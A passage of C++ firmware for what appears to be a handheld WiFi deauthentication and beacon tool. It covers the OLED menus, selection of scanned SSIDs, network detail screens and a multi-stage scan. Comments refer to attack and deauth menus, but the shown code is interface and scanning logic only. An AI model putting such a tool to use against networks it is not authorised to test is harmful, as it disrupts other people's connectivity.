    } else { // seqLen == 4 (例如emoji)
      output += "[?]";
      i += 4;
    }
  }
  return output;
}

// 基础绘制：SSID选择页面（不带高亮）
void drawSsidPageBase(int startIndex) {
  const int MAX_DISPLAY_ITEMS = 4;
  const int ITEM_HEIGHT = 14;
  const int Y_OFFSET = 2;
  const int TEXT_LEFT = 6;
  const int BASELINE_ASCII_OFFSET = 4;
  const int BASELINE_CHINESE_OFFSET = 10;
  const int SSID_RIGHT_LIMIT_X = 102;
  const int STAR_GAP = 20;

  bool allSelected = (SelectedVector.size() == scan_results.size() && !scan_results.empty());
  display.clearDisplay();
  display.setTextSize(1);
  for (int i = 0; i < MAX_DISPLAY_ITEMS && i <= (int)scan_results.size(); i++) {
    int displayIndex = startIndex + i;
    if (displayIndex > (int)scan_results.size()) break;
    if (displayIndex == 0) {
      int yPos = i * ITEM_HEIGHT + Y_OFFSET;
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      const char* label = allSelected ? "> 取消全选 <" : "> 全选 <";
      int w = u8g2_for_adafruit_gfx.getUTF8Width(label);
      int x = (display.width() - w) / 2;
      u8g2_for_adafruit_gfx.setCursor(x, yPos + BASELINE_CHINESE_OFFSET);
      u8g2_for_adafruit_gfx.print(label);
      continue;
    }
    int wifiIndex = displayIndex - 1;
    String ssid = sanitizeForDisplay(scan_results[wifiIndex].ssid);
    if (ssid.length() == 0) {
      char mac[18];
      snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
        scan_results[wifiIndex].bssid[0],
        scan_results[wifiIndex].bssid[1],
        scan_results[wifiIndex].bssid[2],
        scan_results[wifiIndex].bssid[3],
        scan_results[wifiIndex].bssid[4],
        scan_results[wifiIndex].bssid[5]);
      ssid = String(mac);
    }
    bool isSelected = isIndexSelected(wifiIndex);
    bool showIndicator = isSelected;
    if (showIndicator) {
      display.setCursor(3, i * ITEM_HEIGHT + BASELINE_ASCII_OFFSET + Y_OFFSET);
      display.setTextColor(SSD1306_WHITE);
      display.print("[*]");
    }
    int textX = TEXT_LEFT + (isSelected ? STAR_GAP : 0);
    String clipped = utf8TruncateToWidth(ssid, SSID_RIGHT_LIMIT_X - textX);
    if (containsChinese(ssid)) {
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      int textY = i * ITEM_HEIGHT + BASELINE_CHINESE_OFFSET + Y_OFFSET;
      u8g2_for_adafruit_gfx.setCursor(textX, textY);
      u8g2_for_adafruit_gfx.print(clipped);
    } else {
      display.setCursor(textX, i * ITEM_HEIGHT + BASELINE_ASCII_OFFSET + Y_OFFSET);
      display.setTextColor(SSD1306_WHITE);
      display.print(clipped);
    }
    display.setTextColor(SSD1306_WHITE);
    if (isWpa3Security(scan_results[wifiIndex].security_type)) {
      display.drawBitmap(103, i * ITEM_HEIGHT + Y_OFFSET + 3, g_shieldIcon7x7, 7, 7, SSD1306_WHITE);
    }
    display.setCursor(114, i * ITEM_HEIGHT + BASELINE_ASCII_OFFSET + Y_OFFSET);
    display.print(scan_results[wifiIndex].channel >= 36 ? "5G" : "24");
  }
  display.display();
}
// 无刷新版本：用于动画帧
void drawSsidPageBase_NoFlush(int startIndex) {
  const int MAX_DISPLAY_ITEMS = 4;
  const int ITEM_HEIGHT = 14;
  const int Y_OFFSET = 2;
  const int TEXT_LEFT = 6;
  const int BASELINE_ASCII_OFFSET = 4;
  const int BASELINE_CHINESE_OFFSET = 10;
  const int SSID_RIGHT_LIMIT_X = 102;
  const int STAR_GAP = 20;

  bool allSelected = (SelectedVector.size() == scan_results.size() && !scan_results.empty());
  display.clearDisplay();
  display.setTextSize(1);
  for (int i = 0; i < MAX_DISPLAY_ITEMS && i <= (int)scan_results.size(); i++) {
    int displayIndex = startIndex + i;
    if (displayIndex > (int)scan_results.size()) break;
    if (displayIndex == 0) {
      int yPos = i * ITEM_HEIGHT + Y_OFFSET;
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      const char* label = allSelected ? "> 取消全选 <" : "> 全选 <";
      int w = u8g2_for_adafruit_gfx.getUTF8Width(label);
      int x = (display.width() - w) / 2;
      u8g2_for_adafruit_gfx.setCursor(x, yPos + BASELINE_CHINESE_OFFSET);
      u8g2_for_adafruit_gfx.print(label);
      continue;
    }
    int wifiIndex = displayIndex - 1;
    String ssid = sanitizeForDisplay(scan_results[wifiIndex].ssid);
    if (ssid.length() == 0) {
      char mac[18];
      snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
        scan_results[wifiIndex].bssid[0],
        scan_results[wifiIndex].bssid[1],
        scan_results[wifiIndex].bssid[2],
        scan_results[wifiIndex].bssid[3],
        scan_results[wifiIndex].bssid[4],
        scan_results[wifiIndex].bssid[5]);
      ssid = String(mac);
    }
    bool isSelected = isIndexSelected(wifiIndex);
    bool showIndicator = isSelected;
    if (showIndicator) {
      display.setCursor(3, i * ITEM_HEIGHT + BASELINE_ASCII_OFFSET + Y_OFFSET);
      display.setTextColor(SSD1306_WHITE);
      display.print("[*]");
    }
    int textX = TEXT_LEFT + (isSelected ? STAR_GAP : 0);
    String clipped = utf8TruncateToWidth(ssid, SSID_RIGHT_LIMIT_X - textX);
    if (containsChinese(ssid)) {
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      int textY = i * ITEM_HEIGHT + BASELINE_CHINESE_OFFSET + Y_OFFSET;
      u8g2_for_adafruit_gfx.setCursor(textX, textY);
      u8g2_for_adafruit_gfx.print(clipped);
    } else {
      display.setCursor(textX, i * ITEM_HEIGHT + BASELINE_ASCII_OFFSET + Y_OFFSET);
      display.setTextColor(SSD1306_WHITE);
      display.print(clipped);
    }
    display.setTextColor(SSD1306_WHITE);
    if (isWpa3Security(scan_results[wifiIndex].security_type)) {
      display.drawBitmap(103, i * ITEM_HEIGHT + Y_OFFSET + 3, g_shieldIcon7x7, 7, 7, SSD1306_WHITE);
    }
    display.setCursor(114, i * ITEM_HEIGHT + BASELINE_ASCII_OFFSET + Y_OFFSET);
    display.print(scan_results[wifiIndex].channel >= 36 ? "5G" : "24");
  }
}

// 通用动画（首页等使用）：预留右侧滚动条区，圆角与静止样式一致
void animateMove(int yFrom, int yTo, int rectHeight, void (*drawBase)()) {
  animateSelectionGeneric(yFrom, yTo, rectHeight, 4, /*useFullWidth=*/false, /*doubleOutline=*/false, drawBase);
}

// 菜单动画（攻击/信标等）：全宽描边，圆角与静止样式一致
void animateMoveFullWidth(int yFrom, int yTo, int rectHeight, void (*drawBase)(), int cornerRadius) {
  animateSelectionGeneric(yFrom, yTo, rectHeight, cornerRadius, /*useFullWidth=*/true, /*doubleOutline=*/false, drawBase);
}

// 特殊动画：带起始索引（解除认证菜单）
void animateMoveDeauth(int yFrom, int yTo, int rectHeight, int startIndex) {
  g_deauthBaseStartIndex = startIndex;
  animateSelectionGeneric(yFrom, yTo, rectHeight, 2, /*useFullWidth=*/true, /*doubleOutline=*/false, drawDeauthMenuBaseShim);
}

// 特殊动画：SSID页面（带起始索引）
void animateMoveSsid(int yFrom, int yTo, int rectHeight, int startIndex) {
  g_ssidBaseStartIndex = startIndex;
  animateSelectionGeneric(yFrom, yTo, rectHeight, 2, /*useFullWidth=*/true, /*doubleOutline=*/true, drawSsidPageBaseShim);
}

// 特殊动画：首页菜单（带起始索引）- 与攻击页完全一致
void animateMoveHome(int yFrom, int yTo, int rectHeight, int startIndex) {
  g_homeBaseStartIndex = startIndex;
  animateSelectionGeneric(yFrom, yTo, rectHeight, 7, /*useFullWidth=*/false, /*doubleOutline=*/false, drawHomeMenuBasePagedShim);
}

void drawHomeMenu() {
  static int prevState = -1;
  // const int MAX_DISPLAY_ITEMS = 3; // 保持每页３项 - 未使用的变量

  int startIndex = homeStartIndex;
  g_homeBaseStartIndex = startIndex;

  if (prevState == -1) prevState = homeState;

  // 只在选择项改变时播放选择动画，翻页动画由loop函数处理
  if (!g_skipNextSelectAnim && prevState != homeState) {
    int yFrom = HOME_Y_OFFSET + prevState * HOME_ITEM_HEIGHT;
    int yTo = HOME_Y_OFFSET + homeState * HOME_ITEM_HEIGHT;
    // 使用与攻击页完全一致的动画效果
    animateMove(yFrom, yTo, HOME_RECT_HEIGHT, drawHomeMenuBasePagedShim);
    prevState = homeState;
  } else if (g_skipNextSelectAnim) {
    // 跳过一次选择动画后立即恢复
    prevState = homeState;
    g_skipNextSelectAnim = false;
  }

  display.clearDisplay();
  display.setTextSize(1);
  // 计算当前页实际显示的项目数量
  int currentPageItems = (HOME_PAGE_SIZE < (HOME_MAX_ITEMS - startIndex)) ? HOME_PAGE_SIZE : (HOME_MAX_ITEMS - startIndex);
  for (int i = 0; i < currentPageItems; i++) {
    int menuIndex = startIndex + i;
    if (menuIndex >= HOME_MAX_ITEMS) break;
    int rectY = HOME_Y_OFFSET + i * HOME_ITEM_HEIGHT;
    int textY = rectY + 13; // 主菜单文字整体下移2px
    bool isSel = (i == homeState);
    
    // 获取并裁剪标签，防止文字超出选择框范围
    String label = g_homeMenuItems[menuIndex].label;
    int maxTextWidth = display.width() - UI_RIGHT_GUTTER - 15; // 留出箭头和边距
    int labelWidth = u8g2_for_adafruit_gfx.getUTF8Width(label.c_str());
    
    if (labelWidth > maxTextWidth) {
      // UTF-8安全裁剪
      while (label.length() > 0 && 
             u8g2_for_adafruit_gfx.getUTF8Width(label.c_str()) > maxTextWidth - 20) {
        // 移除最后一个字符（UTF-8安全）
        label.remove(label.length() - 1);
        // 跳过UTF-8续字节
        while (label.length() > 0 && ((uint8_t)label[label.length()-1] & 0xC0) == 0x80) {
          label.remove(label.length() - 1);
        }
      }
      label += "..";
    }
    
    if (isSel) {
      // 使用与攻击页完全一致的高亮效果（减去右侧滚动条区域避免覆盖）
      display.fillRoundRect(0, rectY, display.width() - UI_RIGHT_GUTTER, HOME_RECT_HEIGHT, 4, SSD1306_WHITE);
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_BLACK);
      u8g2_for_adafruit_gfx.setCursor(5, textY + 1);
      u8g2_for_adafruit_gfx.print(label);
    } else {
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      u8g2_for_adafruit_gfx.setCursor(5, textY + 1);
      u8g2_for_adafruit_gfx.print(label);
    }
    // 使用与攻击页完全一致的右箭头指示器
    drawRightChevron(rectY, HOME_RECT_HEIGHT, isSel);
  }
  // 绘制滚动条
  drawHomeScrollbar(startIndex);
  display.display();
}

// 首页菜单：统一同步选择状态到全局，并更新基础绘制起始索引
inline void setHomeSelection(int startIndex, int state) {
  homeStartIndex = startIndex;
  homeState = state;
  menustate = homeStartIndex + homeState;
  g_homeBaseStartIndex = homeStartIndex;
}

// 首页菜单：处理"上"按键逻辑，带去抖与翻页动画
inline void homeMoveUp(unsigned long currentTime) {
  if (currentTime - lastDownTime <= DEBOUNCE_DELAY) return;
  if (homeState > 0) {
    setHomeSelection(homeStartIndex, homeState - 1);
  } else if (homeStartIndex > 0) {
    // 向上滚动一项
    int prevStart = homeStartIndex;
    setHomeSelection(homeStartIndex - 1, 0);
    animateHomePageFlip(prevStart, homeStartIndex);
    g_skipNextSelectAnim = true;
  }
  lastDownTime = currentTime;
}

// 首页菜单：处理"下"按键逻辑，带去抖与翻页动画
inline void homeMoveDown(unsigned long currentTime) {
  if (currentTime - lastUpTime <= DEBOUNCE_DELAY) return;
  // 计算当前页实际显示的项目数量
  int currentPageItems = (HOME_PAGE_SIZE < (HOME_MAX_ITEMS - homeStartIndex)) ? HOME_PAGE_SIZE : (HOME_MAX_ITEMS - homeStartIndex);
  if (homeState < currentPageItems - 1) {
    setHomeSelection(homeStartIndex, homeState + 1);
  } else if (homeStartIndex + homeState + 1 < HOME_MAX_ITEMS) {
    // 向下滚动一项（确保不超过总项目数）
    int prevStart = homeStartIndex;
    int nextStartIndex = homeStartIndex + 1;
    // 计算下一页应该显示的项目数量
    int nextPageItems = (HOME_PAGE_SIZE < (HOME_MAX_ITEMS - nextStartIndex)) ? HOME_PAGE_SIZE : (HOME_MAX_ITEMS - nextStartIndex);
    // 设置homeState为最后一行的索引（确保在新页范围内）
    int nextHomeState = (nextPageItems > 0) ? (nextPageItems - 1) : 0;
    setHomeSelection(nextStartIndex, nextHomeState);
    animateHomePageFlip(prevStart, nextStartIndex);
    g_skipNextSelectAnim = true;
  }
  // 当到达最后一页的最后一个项目时，不执行任何操作（阻止继续向下移动）
  lastUpTime = currentTime;
}

// 首页菜单：处理"确认/OK"按键逻辑
inline void handleHomeOk() {
  if (digitalRead(KEY_OK_PIN()) != LOW) return;
  delay(400);
  // 使用统一的动作函数系统
  if (menustate >= 0 && menustate < HOME_MAX_ITEMS) {
    if (g_homeMenuItems[menustate].action != nullptr) {
      g_homeMenuItems[menustate].action();
    }
  }
}

void showWiFiDetails(const WiFiScanResult& wifi) {
    bool exitDetails = false;
    int scrollPosition = 0;
    unsigned long lastScrollTime = 0;
    const unsigned long SCROLL_DELAY = 300;
    int detailsScroll = 0;  // 初始化为0，不直接定位到返回按钮
    const int LINE_HEIGHT = 12; // 增加行高，避免文字重叠
    
    // 添加去抖变量，与首页保持一致
    unsigned long lastUpTime = 0;
    unsigned long lastDownTime = 0;
    unsigned long lastBackTime = 0;
    unsigned long lastOkTime = 0;
    
    while (!exitDetails) {
        unsigned long currentTime = millis();
        
        if (digitalRead(KEY_BACK_PIN()) == LOW) {
            if (currentTime - lastBackTime <= DEBOUNCE_DELAY) continue;
            exitDetails = true;
            continue;
        }
        
        if (digitalRead(KEY_UP_PIN()) == LOW) {
            if (currentTime - lastUpTime <= DEBOUNCE_DELAY) continue;
            if (detailsScroll > 0) detailsScroll--;
            scrollPosition = 0; // 重置滚动位置
            lastUpTime = currentTime;
        }
        
        if (digitalRead(KEY_DOWN_PIN()) == LOW) {
            if (currentTime - lastDownTime <= DEBOUNCE_DELAY) continue;
            if (detailsScroll < 2) detailsScroll++; // 最多滚动2次，因为总共6行，一屏显示4行
            scrollPosition = 0; // 重置滚动位置
            lastDownTime = currentTime;
        }

        if (digitalRead(KEY_OK_PIN()) == LOW) {
            if (currentTime - lastOkTime <= DEBOUNCE_DELAY) continue;
            if (detailsScroll == 2) {
                exitDetails = true;
                continue;
            }
            lastOkTime = currentTime;
        }

        display.clearDisplay();
        display.setTextSize(1);
        
        struct DetailLine {
            String label;
            String value;
            bool isChinese;
        };
        
        DetailLine details[] = {
            {"SSID:", wifi.ssid.length() > 0 ? sanitizeForDisplay(wifi.ssid) : "<隐藏>", containsChinese(wifi.ssid)},
            {"信号:", String(wifi.rssi) + " dBm", true}, 
            {"信道:", String(wifi.channel) + (wifi.channel >= 36 ? " (5G)" : " (2.4G)"), true},
            {"加密:", getSecurityName((rtw_security_t)wifi.security_type) + (isWpa3Security((rtw_security_t)wifi.security_type) ? "(防脱)" : ""), true},
            {"MAC:", wifi.bssid_str, false},
            {"《 返回 》", "", true}
        };

        // 显示详细信息
        for (int i = 0; i < 4 && (i + detailsScroll) < 6; i++) {
            int currentLine = i + detailsScroll;
            int yPos = 5 + (i * LINE_HEIGHT); // 使用更大的行高
            
            if (currentLine == 5) { // 返回选项
                if (detailsScroll == 2) {
                    display.fillRoundRect(0, yPos-1, display.width(), LINE_HEIGHT, 3, WHITE);
                    u8g2_for_adafruit_gfx.setFontMode(1);
                    u8g2_for_adafruit_gfx.setForegroundColor(BLACK);
                    u8g2_for_adafruit_gfx.setCursor(0, yPos+8);
                    u8g2_for_adafruit_gfx.print("《 返回 》");
                    u8g2_for_adafruit_gfx.setForegroundColor(WHITE);
                } else {
                    u8g2_for_adafruit_gfx.setFontMode(1);
                    u8g2_for_adafruit_gfx.setForegroundColor(WHITE);
                    u8g2_for_adafruit_gfx.setCursor(0, yPos+8);
                    u8g2_for_adafruit_gfx.print("《 返回 》");
                }
                continue;
            }

            // 显示标签和值
            if (details[currentLine].isChinese) {
                u8g2_for_adafruit_gfx.setFontMode(1);
                u8g2_for_adafruit_gfx.setForegroundColor(WHITE);
                u8g2_for_adafruit_gfx.setCursor(0, yPos+8);
                u8g2_for_adafruit_gfx.print(details[currentLine].label);
                
                // 统一从冒号后开始显示值，增加间距
                const int VALUE_X = 40; // 减小间距，避免重叠
                
                // 处理值的滚动显示
                String value = details[currentLine].value;
                bool needScroll = false;
                
                // 判断是否需要滚动
                if (containsChinese(value) && value.length() > 15) { // 中文字符串超过15个字符需要滚动
                    needScroll = true;
                } else if (!containsChinese(value) && value.length() > 20) { // 英文字符串超过20个字符需要滚动
                    needScroll = true;
                }
                
                if (needScroll) {
                    // 更新滚动位置（UTF-8感知：按整字推进，避免切碎汉字）
                    if (currentTime - lastScrollTime >= SCROLL_DELAY) {
                        scrollPosition = advanceUtf8Index(value, scrollPosition);
                        if ((size_t)scrollPosition >= value.length()) {
                            scrollPosition = 0;
                        }
                        lastScrollTime = currentTime;
                    }
                    
                    // 创建滚动文本并按像素宽度整字截断
                    String scrolledText = value.substring(scrollPosition) + " " + value.substring(0, scrollPosition);
                    value = utf8ClipToWidthNoEllipsis(scrolledText, display.width() - VALUE_X - 4);
                }
                
                u8g2_for_adafruit_gfx.setCursor(VALUE_X, yPos+8);
                u8g2_for_adafruit_gfx.print(value);
            } else {
                // 非中文标签
                u8g2_for_adafruit_gfx.setFontMode(1);
                u8g2_for_adafruit_gfx.setForegroundColor(WHITE);
                u8g2_for_adafruit_gfx.setCursor(0, yPos+8);
                u8g2_for_adafruit_gfx.print(details[currentLine].label);
                
                // 统一从冒号后开始显示值
                const int VALUE_X = 26;
                if (details[currentLine].value.length() > 0) {
                    String value = details[currentLine].value;
                    bool needScroll = false;
                    
                    // MAC地址可能很长，判断是否需要滚动
                    if (value.length() > 20) {
                        needScroll = true;
                    }
                    
                    if (needScroll) {
                        // 更新滚动位置（UTF-8感知：按整字推进，避免切碎汉字）
                        if (currentTime - lastScrollTime >= SCROLL_DELAY) {
                            scrollPosition = advanceUtf8Index(value, scrollPosition);
                            if ((size_t)scrollPosition >= value.length()) {
                                scrollPosition = 0;
                            }
                            lastScrollTime = currentTime;
                        }
                        
                        // 创建滚动文本并按像素宽度整字截断
                        String scrolledText = value.substring(scrollPosition) + " " + value.substring(0, scrollPosition);
                        value = utf8ClipToWidthNoEllipsis(scrolledText, display.width() - VALUE_X - 4);
                    }
                    
                    if (containsChinese(value)) {
                        u8g2_for_adafruit_gfx.setCursor(VALUE_X, yPos+8);
                        u8g2_for_adafruit_gfx.print(value);
                    } else {
                        display.setCursor(VALUE_X, yPos);
                        display.print(value);
                    }
                }
            }
        }
        
        // 显示滚动指示器
        if (detailsScroll > 0) {
            display.fillTriangle(120, 12, 123, 9, 126, 12, WHITE);
        }
        if (detailsScroll < 1) { // 修改为1
            display.fillTriangle(120, 60, 123, 63, 126, 60, WHITE);
        }
        
        display.display();
        delay(10);
    }
}
void drawssid() {
  const int MAX_DISPLAY_ITEMS = 4; // 每页显示4项
  const int ITEM_HEIGHT = 14; // 增大选项间距
  const int Y_OFFSET = 2; // 添加Y轴偏移量
  const int TEXT_LEFT = 6; // 左内边距
  const int BASELINE_ASCII_OFFSET = 4; // 英文/数字垂直偏移
  const int BASELINE_CHINESE_OFFSET = 10; // 中文垂直偏移
  const int SSID_RIGHT_LIMIT_X = 102; // SSID 文本可用区域右边界（避免与 24/5G 重叠）
  const int STAR_GAP = 20; // 选中标记"[*]"预留的水平间距
  const int ARROW_GAP = 8; // 仅高亮">"时的较小预留间距
  int startIndex = 0;
  scrollindex = 0;
  bool allSelected = (SelectedVector.size() == scan_results.size() && !scan_results.empty());
  
  // 移除未使用的长按相关变量，避免编译告警
  
  unsigned long lastScrollTime = 0;
  const unsigned long SCROLL_DELAY = 300;
  int scrollPosition = 0;
  String currentScrollText = "";
  
  // 添加去抖变量，与首页保持一致
  unsigned long lastUpTime = 0;
  unsigned long lastDownTime = 0;
  
  while(true) {
    unsigned long currentTime = millis();
    // 根据当前选择数量动态计算是否"全选"
    allSelected = (SelectedVector.size() == scan_results.size() && !scan_results.empty());
    
    if(digitalRead(KEY_BACK_PIN())==LOW) break;
    
    if(digitalRead(KEY_OK_PIN()) == LOW) {
      delay(400);
      if(scrollindex == 0) {
        // 切换全选/取消全选
        if (!allSelected) {
          SelectedVector.clear();
          SelectedVector.reserve(scan_results.size());
          for (size_t i = 0; i < scan_results.size(); i++) {
            SelectedVector.push_back((int)i);
          }
          selectedFlags.assign(scan_results.size(), 1);
          allSelected = true;
        } else {
          SelectedVector.clear();
          selectedFlags.assign(scan_results.size(), 0);
          allSelected = false;
        }
      } else {
        // 切换单项选中状态（去除返回项后的新索引）
        toggleSelection(scrollindex - 1);
      }
      unsigned long pressStartTime = millis();
      while (digitalRead(KEY_OK_PIN()) == LOW) {
        if (millis() - pressStartTime >= 800) {
          if (scrollindex >= 1) {
            showWiFiDetails(scan_results[scrollindex - 1]);
          }
          while (digitalRead(KEY_OK_PIN()) == LOW) delay(10);
          break;
        }
      }
      lastDownTime = currentTime;
    }
    
    if(digitalRead(KEY_DOWN_PIN()) == LOW) {
      if (currentTime - lastDownTime <= DEBOUNCE_DELAY) continue;
      scrollPosition = 0;
      // 防止越界：最大只允许移动到最后一个SSID（索引为 scan_results.size()）
      if(scrollindex < (int)scan_results.size()) {
        int prev = scrollindex;
        scrollindex++;
        if(scrollindex - startIndex >= MAX_DISPLAY_ITEMS) {
          startIndex++;
          // 页向下（下一页）：从倒数第二项位置开始移动（第3行，索引 MAX_DISPLAY_ITEMS-2）
          int yFrom = (MAX_DISPLAY_ITEMS-2) * ITEM_HEIGHT + Y_OFFSET - 1;
          int yTo = (MAX_DISPLAY_ITEMS-1) * ITEM_HEIGHT + Y_OFFSET - 1;
          animateMoveSsid(yFrom, yTo, ITEM_HEIGHT + 2, startIndex);
        } else {
          // 在同一页内，执行动画
          int yFrom = (prev - startIndex) * ITEM_HEIGHT + Y_OFFSET - 1; // 与描边一致
          int yTo = (scrollindex - startIndex) * ITEM_HEIGHT + Y_OFFSET - 1;
          animateMoveSsid(yFrom, yTo, ITEM_HEIGHT + 2, startIndex);
        }
      }
      lastUpTime = currentTime;
    }
    
    if(digitalRead(KEY_UP_PIN()) == LOW) {
      if (currentTime - lastUpTime <= DEBOUNCE_DELAY) continue;
      scrollPosition = 0;
      if(scrollindex > 0) {
        int prev = scrollindex;
        scrollindex--;
        if(scrollindex < startIndex && startIndex > 0) {
          startIndex--;
          // 页向上（上一页）：从第二项移动到第一项
          int yFrom = 1 * ITEM_HEIGHT + Y_OFFSET - 1;   // 第二行
          int yTo = 0 * ITEM_HEIGHT + Y_OFFSET - 1;     // 第一行
          animateMoveSsid(yFrom, yTo, ITEM_HEIGHT + 2, startIndex);
          // 让高亮停在第一行
          scrollindex = startIndex;
        } else {
          int yFrom = (prev - startIndex) * ITEM_HEIGHT + Y_OFFSET - 1;
          int yTo = (scrollindex - startIndex) * ITEM_HEIGHT + Y_OFFSET - 1;
          animateMoveSsid(yFrom, yTo, ITEM_HEIGHT + 2, startIndex);
        }
      }
      lastUpTime = currentTime;
    }
    
    display.clearDisplay();
    display.setTextSize(1);
    
    for(int i = 0; i < MAX_DISPLAY_ITEMS && i <= (int)scan_results.size(); i++) {
      int displayIndex = startIndex + i;
      if(displayIndex > (int)scan_results.size()) break;
      
      bool isHighlighted = (displayIndex == scrollindex);
      
      // 顶部仅保留全选/取消全选选项（水平居中）
      if(displayIndex == 0) {
        int yPos = i * ITEM_HEIGHT + Y_OFFSET;
        if(isHighlighted) {
          display.drawRoundRect(0, yPos-2, display.width(), ITEM_HEIGHT + 2, 2, SSD1306_WHITE);
          display.drawRoundRect(1, yPos-1, display.width()-2, ITEM_HEIGHT, 2, SSD1306_WHITE); // 加粗描边
          u8g2_for_adafruit_gfx.setFontMode(1);
          u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
          const char* label = allSelected ? "> 取消全选 <" : "> 全选 <";
          int w = u8g2_for_adafruit_gfx.getUTF8Width(label);
          int x = (display.width() - w) / 2;
          u8g2_for_adafruit_gfx.setCursor(x, yPos + BASELINE_CHINESE_OFFSET);
          u8g2_for_adafruit_gfx.print(label);
        } else {
          u8g2_for_adafruit_gfx.setFontMode(1);
          u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
          const char* label = allSelected ? "> 取消全选 <" : "> 全选 <";
          int w = u8g2_for_adafruit_gfx.getUTF8Width(label);
          int x = (display.width() - w) / 2;
          u8g2_for_adafruit_gfx.setCursor(x, yPos + BASELINE_CHINESE_OFFSET);
          u8g2_for_adafruit_gfx.print(label);
        }
        continue;
      }
      
      // 处理WiFi条目
      int wifiIndex = displayIndex - 1;
      String ssid = sanitizeForDisplay(scan_results[wifiIndex].ssid);
      
      if(ssid.length() == 0) {
        char mac[18];
        snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
          scan_results[wifiIndex].bssid[0],
          scan_results[wifiIndex].bssid[1],
          scan_results[wifiIndex].bssid[2],
          scan_results[wifiIndex].bssid[3],
          scan_results[wifiIndex].bssid[4],
          scan_results[wifiIndex].bssid[5]);
        ssid = String(mac);
      }

      // 修复中文SSID乱码：旧的“按字节滚动”逻辑会切碎UTF-8汉字，
      // 新的UTF-8感知滚动在下方渲染段中处理，这里不再二次旋转字符串。
      
      // 处理文本显示
      {
        // 统一高亮描边：中英文都画边框
        if(isHighlighted) {
          int rectY = i * ITEM_HEIGHT - 1 + Y_OFFSET;
          display.drawRoundRect(0, rectY, display.width(), ITEM_HEIGHT + 2, 2, SSD1306_WHITE);
          display.drawRoundRect(1, rectY+1, display.width()-2, ITEM_HEIGHT-0, 2, SSD1306_WHITE); // 加粗描边
        }

        // 左侧指示：选中显示"[*]", 未选中但高亮显示">", 其余不显示
        bool isSelected = isIndexSelected(wifiIndex);
        bool showIndicator = isSelected || (isHighlighted && !isSelected);
        if (showIndicator) {
          display.setCursor(3, i * ITEM_HEIGHT + BASELINE_ASCII_OFFSET + Y_OFFSET);
          display.setTextColor(SSD1306_WHITE);
          if (isSelected) {
            display.print("[*]");
          } else {
            display.print('>');
          }
        }

        {
          int textX = TEXT_LEFT + (isSelected ? STAR_GAP : (showIndicator ? ARROW_GAP : 0));
          int maxW = SSID_RIGHT_LIMIT_X - textX;
          String renderText = ssid;
          if (isHighlighted) {
            int textW = u8g2_for_adafruit_gfx.getUTF8Width(renderText.c_str());
            if (textW > maxW) {
              if (currentTime - lastScrollTime >= SCROLL_DELAY) {
                scrollPosition = advanceUtf8Index(renderText, scrollPosition);
                if (scrollPosition >= (int)renderText.length()) scrollPosition = 0;
                lastScrollTime = currentTime;
              }
              String rotated = renderText.substring(scrollPosition) + renderText.substring(0, scrollPosition);
              renderText = utf8ClipToWidthNoEllipsis(rotated, maxW);
            } else {
              renderText = utf8ClipToWidthNoEllipsis(renderText, maxW);
            }
          } else {
            renderText = utf8TruncateToWidth(renderText, maxW);
          }

          if(containsChinese(ssid)) {
            u8g2_for_adafruit_gfx.setFontMode(1);
            u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
            int textY = i * ITEM_HEIGHT + BASELINE_CHINESE_OFFSET + Y_OFFSET + (isHighlighted ? 1 : 0);
            u8g2_for_adafruit_gfx.setCursor(textX, textY);
            u8g2_for_adafruit_gfx.print(renderText);
          } else {
            display.setCursor(textX, i * ITEM_HEIGHT + BASELINE_ASCII_OFFSET + Y_OFFSET);
            display.setTextColor(SSD1306_WHITE);
            display.print(renderText);
          }
        }
      }
      
      // 显示信道类型
      display.setTextColor(SSD1306_WHITE);
      if (isWpa3Security(scan_results[wifiIndex].security_type)) {
        display.drawBitmap(103, i * ITEM_HEIGHT + Y_OFFSET + 3, g_shieldIcon7x7, 7, 7, SSD1306_WHITE);
      }
      display.setCursor(114, i * ITEM_HEIGHT + BASELINE_ASCII_OFFSET + Y_OFFSET);
      display.print(scan_results[wifiIndex].channel >= 36 ? "5G" : "24");
      
      display.setTextColor(SSD1306_WHITE);
    }
    
    // 滚动条已移除
    display.display();
  }
}
void drawscan() {
  Serial.println("=== 开始WiFi网络扫描 ===");
  const unsigned long SCAN_TIMEOUT_MS = 2500;
  performScanWithUI("扫描中...", SCAN_TIMEOUT_MS, -1);
}

// 深度扫描：多种扫描方式发现更多有效SSID
void drawDeepScan() {
  Serial.println("=== 开始WiFi网络深度扫描 ===");
  performAdvancedDeepScan();
}

// 高级深度扫描：使用多种扫描策略
void performAdvancedDeepScan() {
  while (true) {
    display.clearDisplay();
    display.setTextColor(SSD1306_WHITE);
    display.setTextSize(1);

    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    int titleW = u8g2_for_adafruit_gfx.getUTF8Width("深度扫描中...");
    int titleX = (display.width() - titleW) / 2;
    u8g2_for_adafruit_gfx.setCursor(titleX, 24);
    u8g2_for_adafruit_gfx.print("深度扫描中...");
    display.display();

    // 清空之前的结果
    scan_results.clear();
    SelectedVector.clear();
    g_scanDone = false;
    
    // 存储所有扫描结果的集合，用于去重
    SsidSet uniqueSSIDs;
    std::vector<WiFiScanResult> allResults;
    
    // 扫描策略1：标准扫描（快速）
    Serial.println("=== 策略1: 标准扫描 ===");
    updateScanProgress(1, 3, "标准扫描");
    performSingleScan("标准扫描", 4000, allResults, uniqueSSIDs);
    
    // 扫描策略2：按信道逐个扫描（2.4G + 5G频段）
